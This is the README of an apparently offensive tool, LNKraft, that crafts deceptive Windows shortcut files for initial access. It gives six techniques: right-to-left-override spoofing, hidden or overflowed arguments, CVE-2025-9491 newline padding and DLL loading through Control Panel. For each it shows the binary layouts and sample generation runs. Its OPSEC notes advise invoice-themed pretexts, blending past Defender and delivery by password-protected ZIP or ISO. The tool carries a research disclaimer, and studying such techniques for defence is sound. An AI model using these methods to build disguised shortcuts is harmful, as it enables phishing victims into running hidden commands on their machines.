# LNKraft
![Tool Preview](source/lnk.png)
LNK payload crafter for Windows shortcut-based initial access and execution.  
Developed by Maverick | Inspired by NorthSec 2026



https://github.com/user-attachments/assets/8bfdfb55-24b7-457f-a2d9-95921f8b226a



---

## Requirements

- Python 3.8+
- No external dependencies

---

## Usage

```
python3 LNKraft.py
```

An interactive menu walks you through technique selection and input collection. The tool writes a `.lnk` file to disk.

---

## Techniques

### 1  Spoof EXE / Show Args / Enable Target

The IDList points to the real executable. A right-to-left override character (`U+202E`) is appended to the fake display path, which causes Windows Explorer to visually reverse the characters that follow  making the filename appear to end in a benign extension (e.g. `.pdf`) while the actual target runs a different binary. ExtraData carries the fake path in both its ANSI and UTF-16LE slots.

Arguments remain visible in the Properties dialog. The Target field is active.

**Binary layout:**
```
ShellLinkHeader  → HasLinkTargetIDList | HasArguments | HasIconLocation | IsUnicode | HasExpString
LinkTargetIDList → real target path
StringData       → arguments, icon path
ExtraData        → fake display path (ANSI + UTF-16LE)
```


Example :

```csharp
┌──(kali㉿kali)-[~/Desktop/LNKraft-main/source]
└─$ python3 LNKraft.py         

    __    _   ____ __            ______
   / /   / | / / //_/_________ _/ __/ /_
  / /   /  |/ / ,<  / ___/ __ `/ /_/ __/
 / /___/ /|  / /| |/ /  / /_/ / __/ /_
/_____/_/ |_/_/ |_/_/   \__,_/_/  \__/

      LNK Payload Crafter
      Developed by Maverick | Inspired by NorthSec 2026

  Select LNK type:

  [1] Spoof EXE / Show Args / Enable Target
      Spoof the displayed exe, args remain visible in Properties, target field enabled

  [2] Real EXE / Hide Args / Disable Target
      Real exe shown, args fully hidden, target field disabled

  [3] Spoof EXE / Overflow Args / Disable Target
      Spoof exe, visually overflow args, target field disabled [NOT for Win11 24H2+]

  [4] Spoof EXE / Hide Args / Disable Target
      Spoof exe, fully hide args, target field disabled

  [5] CVE-2025-9491
      CVE-2025-9491, newline padding hides args, only exe shown in Properties

  [6] Spoof EXE / RunDLL / Disable Target
      Load arbitrary DLL via Control Panel trick, target field disabled

  Choice [1-6] : 1

  Configuring: Spoof EXE / Show Args / Enable Target

  Target executable (e.g. C:\Windows\System32\cmd.exe) : C:\Windows\System32\cmd.exe
  Command-line arguments (/c powershell -enc <base64>) [optional] : /c ping 127.0.0.1
  Fake displayed path (e.g. C:\Users\Public\invoice.pdf) : C:\Users\Public\invoice.pdf    
  Working directory (e.g. C:\Windows\System32) [optional] : 

  Icon settings

  Icon path (.exe or .ico) [%PROGRAMFILES(x86)%\Microsoft\Edge\Application\msedge.exe] [optional] : %PROGRAMFILES(x86)%\Microsoft\Edge\Application\msedge.exe
  Output filename (e.g. invoice.lnk) [shortcut.lnk] : invoice.lnk

  LNK structure preview:
  ShellLinkHeader         LinkFlags 0x000002E1: HasLinkTargetIDList, HasArguments, HasIconLocation, IsUnicode, HasExpString
  LinkTargetIDList        C:\Windows\System32\cmd.exe
  LinkInfo                (none)
  StringData/Args         /c ping 127.0.0.1
  ExtraData/Fake          "C:\Users\Public\invoice.pdf"

  Generate LNK? [Y/n] : Y

  [+] LNK generated: /home/kali/Desktop/LNKraft-main/source/invoice.lnk
  [+] Size: 1164 bytes
```
---

### 2  Real EXE / Hide Args / Disable Target

The IDList points to the real executable. Arguments are written to StringData normally. ExtraData ANSI and UTF-16LE slots are zeroed out, which disables the Target and Arguments fields in the Properties dialog  the user cannot inspect the command.

**Binary layout:**
```
ShellLinkHeader  → HasLinkTargetIDList | HasWorkingDir | HasArguments | HasIconLocation | IsUnicode | HasExpString
LinkTargetIDList → real target path
StringData       → working dir, arguments, icon path
ExtraData        → zeroed (260-byte ANSI + 520-byte UTF-16LE)
```
Example :

```csharp
┌──(kali㉿kali)-[~/Desktop/LNKraft-main/source]
└─$ python3 LNKraft.py

    __    _   ____ __            ______
   / /   / | / / //_/_________ _/ __/ /_
  / /   /  |/ / ,<  / ___/ __ `/ /_/ __/
 / /___/ /|  / /| |/ /  / /_/ / __/ /_
/_____/_/ |_/_/ |_/_/   \__,_/_/  \__/

      LNK Payload Crafter
      Developed by Maverick | Inspired by NorthSec 2026

  Select LNK type:

  [1] Spoof EXE / Show Args / Enable Target
      Spoof the displayed exe, args remain visible in Properties, target field enabled

  [2] Real EXE / Hide Args / Disable Target
      Real exe shown, args fully hidden, target field disabled

  [3] Spoof EXE / Overflow Args / Disable Target
      Spoof exe, visually overflow args, target field disabled [NOT for Win11 24H2+]

  [4] Spoof EXE / Hide Args / Disable Target
      Spoof exe, fully hide args, target field disabled

  [5] CVE-2025-9491
      CVE-2025-9491, newline padding hides args, only exe shown in Properties

  [6] Spoof EXE / RunDLL / Disable Target
      Load arbitrary DLL via Control Panel trick, target field disabled

  Choice [1-6] : 2

  Configuring: Real EXE / Hide Args / Disable Target

  Target executable (e.g. C:\Windows\System32\cmd.exe) : C:\Windows\System32\calc.exe
  Working directory (e.g. C:\Windows\System32) [optional] : C:\Users\akchh\Desktop

  Icon settings

  Icon path (.exe or .ico) [%PROGRAMFILES(x86)%\Microsoft\Edge\Application\msedge.exe] [optional] : %PROGRAMFILES(x86)%\Microsoft\Edge\Application\msedge.exe
  Output filename (e.g. invoice.lnk) [shortcut.lnk] : new_invoice.lnk

  LNK structure preview:
  ShellLinkHeader         LinkFlags 0x000002B3: HasLinkTargetIDList, HasWorkingDir, HasArguments, HasIconLocation, IsUnicode, HasExpString
  LinkTargetIDList        C:\Windows\System32\calc.exe
  LinkInfo                (none)
  StringData/Args         (none)
  ExtraData/Fake          (null)

  Generate LNK? [Y/n] : Y

  [+] LNK generated: /home/kali/Desktop/LNKraft-main/source/new_invoice.lnk
  [+] Size: 1176 bytes
```

---

### 3  Spoof EXE / Overflow Args / Disable Target

The IDList contains a 1000-character filename which overflows the visible arguments field in Properties. The real target is supplied via `LinkInfo` using a `CommonNetworkRelativeLink` structure rather than the IDList. ExtraData carries the fake display path.

Does not work on Windows 11 24H2 and later.

**Binary layout:**
```
ShellLinkHeader  → HasLinkTargetIDList | HasLinkInfo | HasArguments | HasIconLocation | IsUnicode | HasExpString
LinkTargetIDList → oversized filename (1000-char overflow)
LinkInfo         → CommonNetworkRelativeLink → real target
StringData       → arguments, icon path
ExtraData        → fake display path (ANSI + UTF-16LE)
```
Example :

```csharp
┌──(kali㉿kali)-[~/Desktop/LNKraft-main/source]
└─$ python3 LNKraft.py

    __    _   ____ __            ______
   / /   / | / / //_/_________ _/ __/ /_
  / /   /  |/ / ,<  / ___/ __ `/ /_/ __/
 / /___/ /|  / /| |/ /  / /_/ / __/ /_
/_____/_/ |_/_/ |_/_/   \__,_/_/  \__/

      LNK Payload Crafter
      Developed by Maverick | Inspired by NorthSec 2026

  Select LNK type:

  [1] Spoof EXE / Show Args / Enable Target
      Spoof the displayed exe, args remain visible in Properties, target field enabled

  [2] Real EXE / Hide Args / Disable Target
      Real exe shown, args fully hidden, target field disabled

  [3] Spoof EXE / Overflow Args / Disable Target
      Spoof exe, visually overflow args, target field disabled [NOT for Win11 24H2+]

  [4] Spoof EXE / Hide Args / Disable Target
      Spoof exe, fully hide args, target field disabled

  [5] CVE-2025-9491
      CVE-2025-9491, newline padding hides args, only exe shown in Properties

  [6] Spoof EXE / RunDLL / Disable Target
      Load arbitrary DLL via Control Panel trick, target field disabled

  Choice [1-6] : 3

  Configuring: Spoof EXE / Overflow Args / Disable Target

  Target executable (e.g. C:\Windows\System32\cmd.exe) : C:\Windows\System32\calc.exe
  Command-line arguments (/c powershell -enc <base64>) [optional] : 
  Fake displayed path (e.g. C:\Users\Public\invoice.pdf) : C:\Users\Public\new_gen.pdf
  Working directory (e.g. C:\Windows\System32) [optional] : C:\Users\akchh\Desktop 

  Icon settings

  Icon path (.exe or .ico) [%PROGRAMFILES(x86)%\Microsoft\Edge\Application\msedge.exe] [optional] : %PROGRAMFILES(x86)%\Microsoft\Edge\Application\msedge.exe
  Output filename (e.g. invoice.lnk) [shortcut.lnk] : shortcut.lnk

  [!] Overflow method does NOT work on Windows 11 24H2 and later

  LNK structure preview:
  ShellLinkHeader         LinkFlags 0x000002E3: HasLinkTargetIDList, HasLinkInfo, HasArguments, HasIconLocation, IsUnicode, HasExpString
  LinkTargetIDList        C:\Windows\System32\calc.exe
  LinkInfo                CommonNetworkRelativeLink
  StringData/Args         (none)
  ExtraData/Fake          "C:\Users\Public\new_gen.pdf"

  Generate LNK? [Y/n] : Y

  [+] LNK generated: /home/kali/Desktop/LNKraft-main/source/shortcut.lnk
  [+] Size: 3174 bytes
```

---

### 4  Spoof EXE / Hide Args / Disable Target

The IDList resolves through the fake path rather than the real target. ExtraData ANSI slot carries the real executable path; the UTF-16LE slot is left empty. When Windows resolves the shortcut, the ANSI slot redirects execution. The Target and Arguments fields in Properties are disabled.

**Binary layout:**
```
ShellLinkHeader  → HasLinkTargetIDList | HasArguments | HasIconLocation | HasExpString
LinkTargetIDList → fake path
StringData       → working dir, arguments, icon path (ANSI-encoded)
ExtraData        → real target (ANSI slot only, UTF-16LE empty)
```
Example :

```csharp
┌──(kali㉿kali)-[~/Desktop/LNKraft-main/source]
└─$ python3 LNKraft.py   

    __    _   ____ __            ______
   / /   / | / / //_/_________ _/ __/ /_
  / /   /  |/ / ,<  / ___/ __ `/ /_/ __/
 / /___/ /|  / /| |/ /  / /_/ / __/ /_
/_____/_/ |_/_/ |_/_/   \__,_/_/  \__/

      LNK Payload Crafter
      Developed by Maverick | Inspired by NorthSec 2026

  Select LNK type:

  [1] Spoof EXE / Show Args / Enable Target
      Spoof the displayed exe, args remain visible in Properties, target field enabled

  [2] Real EXE / Hide Args / Disable Target
      Real exe shown, args fully hidden, target field disabled

  [3] Spoof EXE / Overflow Args / Disable Target
      Spoof exe, visually overflow args, target field disabled [NOT for Win11 24H2+]

  [4] Spoof EXE / Hide Args / Disable Target
      Spoof exe, fully hide args, target field disabled

  [5] CVE-2025-9491
      CVE-2025-9491, newline padding hides args, only exe shown in Properties

  [6] Spoof EXE / RunDLL / Disable Target
      Load arbitrary DLL via Control Panel trick, target field disabled

  Choice [1-6] : 4

  Configuring: Spoof EXE / Hide Args / Disable Target

  Target executable (e.g. C:\Windows\System32\cmd.exe) : C:\Windows\System32\calc.exe
  Command-line arguments (/c powershell -enc <base64>) [optional] : 
  Fake displayed path (e.g. C:\Users\Public\invoice.pdf) : C:\Users\akchh\Desktop\target.pdf
  Working directory (e.g. C:\Windows\System32) [optional] : C:\Users\akchh\Desktop 

  Icon settings

  Icon path (.exe or .ico) [%PROGRAMFILES(x86)%\Microsoft\Edge\Application\msedge.exe] [optional] : %PROGRAMFILES(x86)%\Microsoft\Edge\Application\msedge.exe
  Output filename (e.g. invoice.lnk) [shortcut.lnk] : new_shortcut.lnk

  LNK structure preview:
  ShellLinkHeader         LinkFlags 0x000002C1: HasLinkTargetIDList, HasArguments, HasIconLocation, HasExpString
  LinkTargetIDList        C:\Windows\System32\calc.exe
  LinkInfo                (none)
  StringData/Args         (none)
  ExtraData/Fake          "C:\Users\akchh\Desktop\target.pdf"

  Generate LNK? [Y/n] : Y

  [+] LNK generated: /home/kali/Desktop/LNKraft-main/source/new_shortcut.lnk
  [+] Size: 1121 bytes
```

---

### 5  CVE-2025-9491

No IDList is present. The Arguments StringData field is prefixed with 256 bytes of `\x0A\x0D` padding (128 repetitions). This padding causes Windows to skip rendering the arguments in the Properties dialog, so only the executable path is shown. The real command follows after the padding.

**Binary layout:**
```
ShellLinkHeader  → HasArguments | HasIconLocation | HasExpString
(no IDList)
StringData       → 256-byte \x0A\x0D padding + real command, icon path (ANSI-encoded)
ExtraData        → real target path (ANSI + UTF-16LE)
```
Example :

```csharp
┌──(kali㉿kali)-[~/Desktop/LNKraft-main/source]
└─$ python3 LNKraft.py

    __    _   ____ __            ______
   / /   / | / / //_/_________ _/ __/ /_
  / /   /  |/ / ,<  / ___/ __ `/ /_/ __/
 / /___/ /|  / /| |/ /  / /_/ / __/ /_
/_____/_/ |_/_/ |_/_/   \__,_/_/  \__/

      LNK Payload Crafter
      Developed by Maverick | Inspired by NorthSec 2026

  Select LNK type:

  [1] Spoof EXE / Show Args / Enable Target
      Spoof the displayed exe, args remain visible in Properties, target field enabled

  [2] Real EXE / Hide Args / Disable Target
      Real exe shown, args fully hidden, target field disabled

  [3] Spoof EXE / Overflow Args / Disable Target
      Spoof exe, visually overflow args, target field disabled [NOT for Win11 24H2+]

  [4] Spoof EXE / Hide Args / Disable Target
      Spoof exe, fully hide args, target field disabled

  [5] CVE-2025-9491
      CVE-2025-9491, newline padding hides args, only exe shown in Properties

  [6] Spoof EXE / RunDLL / Disable Target
      Load arbitrary DLL via Control Panel trick, target field disabled

  Choice [1-6] : 5

  Configuring: CVE-2025-9491

  Target executable (e.g. C:\Windows\System32\cmd.exe) : C:\Windows\System32\cmd.exe
  Command-line arguments (/c powershell -enc <base64>) : /c echo you've been fooled ; ping 127.0.0.1
  Working directory (e.g. C:\Windows\System32) [optional] : C:\Users\akchh\Desktop

  Icon settings

  Icon path (.exe or .ico) [%PROGRAMFILES(x86)%\Microsoft\Edge\Application\msedge.exe] [optional] : %PROGRAMFILES(x86)%\Microsoft\Edge\Application\msedge.exe
  Output filename (e.g. invoice.lnk) [shortcut.lnk] : new_gen_invoice.lnk

  LNK structure preview:
  ShellLinkHeader         LinkFlags 0x00000260: HasArguments, HasIconLocation, HasExpString
  LinkTargetIDList        (none)
  LinkInfo                (none)
  StringData/Args         /c echo you've been fooled ; ping 127.0.0.1
  ExtraData/Fake          (null)

  Generate LNK? [Y/n] : Y

  [+] LNK generated: /home/kali/Desktop/LNKraft-main/source/new_gen_invoice.lnk
  [+] Size: 1228 bytes
```

---

### 6  Spoof EXE / RunDLL / Disable Target

Uses the Control Panel IDList structure. The third ItemID carries a CPL-style entry containing the target DLL path encoded in UTF-16LE. When the shortcut is opened, Windows passes the path to `rundll32` or the CPL host process. The Target field in Properties is disabled.

**Binary layout:**
```
ShellLinkHeader  → HasLinkTargetIDList | HasIconLocation | EnableTargetMetadata
LinkTargetIDList → CONTROL_PANEL ItemID + CPL descriptor ItemID + payload ItemID (UTF-16LE DLL path)
StringData       → icon path (ANSI-encoded)
```
Example :

```csharp
┌──(kali㉿kali)-[~/Desktop/LNKraft-main/source]
└─$ python3 LNKraft.py

    __    _   ____ __            ______
   / /   / | / / //_/_________ _/ __/ /_
  / /   /  |/ / ,<  / ___/ __ `/ /_/ __/
 / /___/ /|  / /| |/ /  / /_/ / __/ /_
/_____/_/ |_/_/ |_/_/   \__,_/_/  \__/

      LNK Payload Crafter
      Developed by Maverick | Inspired by NorthSec 2026

  Select LNK type:

  [1] Spoof EXE / Show Args / Enable Target
      Spoof the displayed exe, args remain visible in Properties, target field enabled

  [2] Real EXE / Hide Args / Disable Target
      Real exe shown, args fully hidden, target field disabled

  [3] Spoof EXE / Overflow Args / Disable Target
      Spoof exe, visually overflow args, target field disabled [NOT for Win11 24H2+]

  [4] Spoof EXE / Hide Args / Disable Target
      Spoof exe, fully hide args, target field disabled

  [5] CVE-2025-9491
      CVE-2025-9491, newline padding hides args, only exe shown in Properties

  [6] Spoof EXE / RunDLL / Disable Target
      Load arbitrary DLL via Control Panel trick, target field disabled

  Choice [1-6] : 6

  Configuring: Spoof EXE / RunDLL / Disable Target

  Target DLL path (e.g. C:\Windows\Temp\payload.dll) : C:\Windows\System32\MessagingService.dll
  Command-line arguments [optional] : 
  Fake displayed path (e.g. C:\Users\Public\invoice.pdf) : C:\Users\akchh\Desktop\inv.pdf
  Working directory (e.g. C:\Windows\System32) [optional] : C:\Users\akchh\Desktop

  Icon settings

  Icon path (.exe or .ico) [%PROGRAMFILES(x86)%\Microsoft\Edge\Application\msedge.exe] [optional] : %PROGRAMFILES(x86)%\Microsoft\Edge\Application\msedge.exe
  Output filename (e.g. invoice.lnk) [shortcut.lnk] : inv_new1.lnk

  LNK structure preview:
  ShellLinkHeader         LinkFlags 0x000800C1: HasLinkTargetIDList, HasIconLocation, EnableTargetMetadata
  LinkTargetIDList        C:\Windows\System32\MessagingService.dll
  LinkInfo                (none)
  StringData/Args         (none)
  ExtraData/Fake          "C:\Users\akchh\Desktop\inv.pdf"

  Generate LNK? [Y/n] : Y

  [+] LNK generated: /home/kali/Desktop/LNKraft-main/source/inv_new1.lnk
  [+] Size: 341 bytes
```

---

## LNK Binary Structure Reference

| Section | Description |
|---|---|
| `ShellLinkHeader` | 76-byte fixed header. Contains `LinkFlags`, `FileAttributes`, `ShowCommand`, and `LinkCLSID` (`{00021401-0000-0000-C000-000000000046}`). |
| `LinkTargetIDList` | Variable-length list of `ItemID` entries representing a filesystem path. Terminated with a 2-byte null. Present when `HasLinkTargetIDList` is set. |
| `LinkInfo` | Volume and path information. Used in technique 3 to supply the real target via `CommonNetworkRelativeLink`. |
| `StringData` | Sequence of counted Unicode or ANSI strings: `WorkingDir`, `Arguments`, `IconLocation`. Presence controlled by `LinkFlags`. |
| `ExtraData` | Block of type `0xA0000001`, size `0x314`. Contains a 260-byte ANSI path slot and a 520-byte UTF-16LE path slot. Used to pass a fake or real path to the shell resolver. |

The `LinkCLSID` value is fixed across all LNK files and identifies the shell link class.

---

## OPSEC Notes

- The default icon (`msedge.exe`, index 11) mimics a browser shortcut. Swap it for an icon that fits your pretext.
- Filename and icon together carry more weight than the technique alone  a file named `invoice.lnk` with a PDF icon is more convincing than the reverse.
- Technique 3 (overflow) is broken on Windows 11 24H2+. Test your target OS before use.
- Technique 6 (Control Panel / DLL) may trigger Defender heuristics depending on the DLL. Stage from a path that blends in.
- None of these bypass mark-of-the-web enforcement. Delivery method (email attachment, ISO, ZIP with password) matters.

---

## Disclaimer

This tool is intended for security research, and lab environments. Use against systems without explicit written permission is illegal. The author accepts no liability for misuse.

---
## References

- [Watch the Conference on YouTube](https://youtu.be/FUtaKqnWoR8)
- [lnk-it-up](https://github.com/wietze/lnk-it-up/)
- [trust-me-im-a-shortcut](https://www.wietzebeukema.nl/blog/trust-me-im-a-shortcut)
- [Microsoft Docs — Shell Link](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-shllink/747629b3-b5be-452a-8101-b9a2ec49978c)

---
## Credits
This tool was inspired by research from [Wieze](https://x.com/wietze).
